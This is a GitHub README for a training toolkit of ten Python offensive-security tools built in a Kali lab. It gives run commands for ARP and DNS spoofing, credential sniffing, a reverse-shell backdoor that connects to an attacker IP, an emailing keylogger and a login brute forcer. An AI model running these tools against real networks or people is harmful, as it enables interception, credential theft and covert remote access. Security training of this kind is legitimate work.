# 🐍 Python Ethical Hacking Toolkit

> 10 offensive security tools built from scratch in Python.  
> Developed as part of hands-on ethical hacking training — tested in a live Kali Linux lab.

---

## ⚠️ Disclaimer

**These tools are for educational purposes and authorised security testing only.**  
Only use them on systems you own or have explicit written permission to test.  
The author takes no responsibility for misuse.

---

## 🛠 Tools

| # | Tool | Description | Key Libraries |
|---|------|-------------|---------------|
| 01 | [MAC Changer](./01_mac_changer/) | Change/spoof network interface MAC address | subprocess, argparse |
| 02 | [Network Scanner](./02_network_scanner/) | ARP-based host discovery on local network | scapy |
| 03 | [ARP Spoofer + Detector](./03_arp_spoofer/) | MITM via ARP cache poisoning + detection | scapy |
| 04 | [Packet Sniffer](./04_packet_sniffer/) | Capture HTTP traffic & extract credentials | scapy |
| 05 | [DNS Spoofer](./05_dns_spoofer/) | Intercept DNS queries and redirect traffic | scapy, netfilterqueue |
| 06 | [Reverse Backdoor (C2)](./06_reverse_backdoor/) | Remote shell with file upload/download | socket, subprocess |
| 07 | [Keylogger](./07_keylogger/) | Capture keystrokes and email logs remotely | pynput, smtplib |
| 08 | [Vulnerability Scanner](./08_vuln_scanner/) | Detect XSS, SQLi, hidden directories | requests, bs4 |
| 09 | [Website Spider](./09_website_spider/) | Crawl sites + enumerate subdomains | requests, bs4 |
| 10 | [Login Brute Forcer](./10_login_bruteforcer/) | Multi-threaded HTTP form brute force | requests, threading |

---

## ⚙️ Setup

### Requirements
- Python 3.8+
- Kali Linux (recommended) or Ubuntu
- Root/sudo privileges for most tools

### Install dependencies

```bash
pip install -r requirements.txt
```

Or install per tool:

```bash
# Network tools
pip install scapy

# DNS Spoofer (also needs system package)
pip install netfilterqueue
sudo apt install libnetfilter-queue-dev

# Web tools
pip install requests bs4

# Keylogger
pip install pynput
```

---

## 🔬 Lab Setup

All tools were developed and tested in the following environment:

```
Attacker:  Kali Linux 2024 (VMware VM)
Target:    Windows 10 / Ubuntu 22.04 (VMware VM)
Network:   NAT / Host-only (isolated lab network)
```

---

## 📖 Tool Details

### 01 — MAC Changer
Changes the MAC address of a network interface to hide identity.
```bash
sudo python mac_changer.py -i eth0 -m 00:11:22:33:44:55
sudo python mac_changer.py -i eth0 --random
```

### 02 — Network Scanner
Discovers all live hosts on a subnet using ARP requests.
```bash
sudo python network_scanner.py -t 192.168.1.1/24
```

### 03 — ARP Spoofer + Detector
**Spoofer:** Performs MITM by poisoning ARP caches of target and gateway.
```bash
# Enable IP forwarding first
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
sudo python arp_spoof.py -t 192.168.1.5 -g 192.168.1.1
```
**Detector:** Monitors for ARP spoofing on the network.
```bash
sudo python arp_detector.py
```

### 04 — Packet Sniffer
Captures HTTP traffic. Best used after ARP spoofing (MITM).
```bash
sudo python packet_sniffer.py
sudo python packet_sniffer.py -i eth0
```

### 05 — DNS Spoofer
Redirects DNS queries to an attacker-controlled IP.
```bash
# Set up iptables rule first
sudo iptables -I FORWARD -j NFQUEUE --queue-num 0
sudo python dns_spoofer.py -d www.google.com -r 192.168.1.100
# Cleanup after
sudo iptables --flush
```

### 06 — Reverse Backdoor (C2)
Two-part tool: listener runs on attacker, backdoor runs on target.
```bash
# On Kali (attacker):
python listener.py -p 4444

# On target (after editing ATTACKER_IP in backdoor.py):
python backdoor.py
```

### 07 — Keylogger
Captures keystrokes and emails them. Configure email settings in the file.
```bash
python keylogger.py
```

### 08 — Vulnerability Scanner
Scans web apps for XSS, SQL Injection, and exposed directories.
```bash
python vuln_scanner.py -u http://target.com --all
python vuln_scanner.py -u http://target.com --xss --sqli
```

### 09 — Website Spider
Crawls a website and optionally enumerates subdomains.
```bash
python spider.py -u http://target.com
python spider.py -u http://target.com --subdomains --depth 3
```

### 10 — Login Brute Forcer
Multi-threaded HTTP form brute force with wordlist support.
```bash
python bruteforcer.py -u http://target.com/login -w /usr/share/wordlists/rockyou.txt
python bruteforcer.py -u http://target.com/login -w wordlist.txt --username admin --threads 20
```

---

## 🎓 Learning Reference

Course: **Python & Ethical Hacking — From Scratch** (Udemy, zSecurity / Zaid Sabih)  
Duration: 25 hours  
Topics covered: Network hacking, MITM attacks, malware development, web pentesting

---

## 👤 Author

**Gopal Boddapati**  
MSc Cybersecurity — University of Hertfordshire, UK (First Class)  
📧 gopalbvs@outlook.com  
🔗 [LinkedIn](https://linkedin.com/in/gopal-boddapati) | [SailPoint Portfolio](https://gopalbvs.github.io/sailpoint-portfolio)
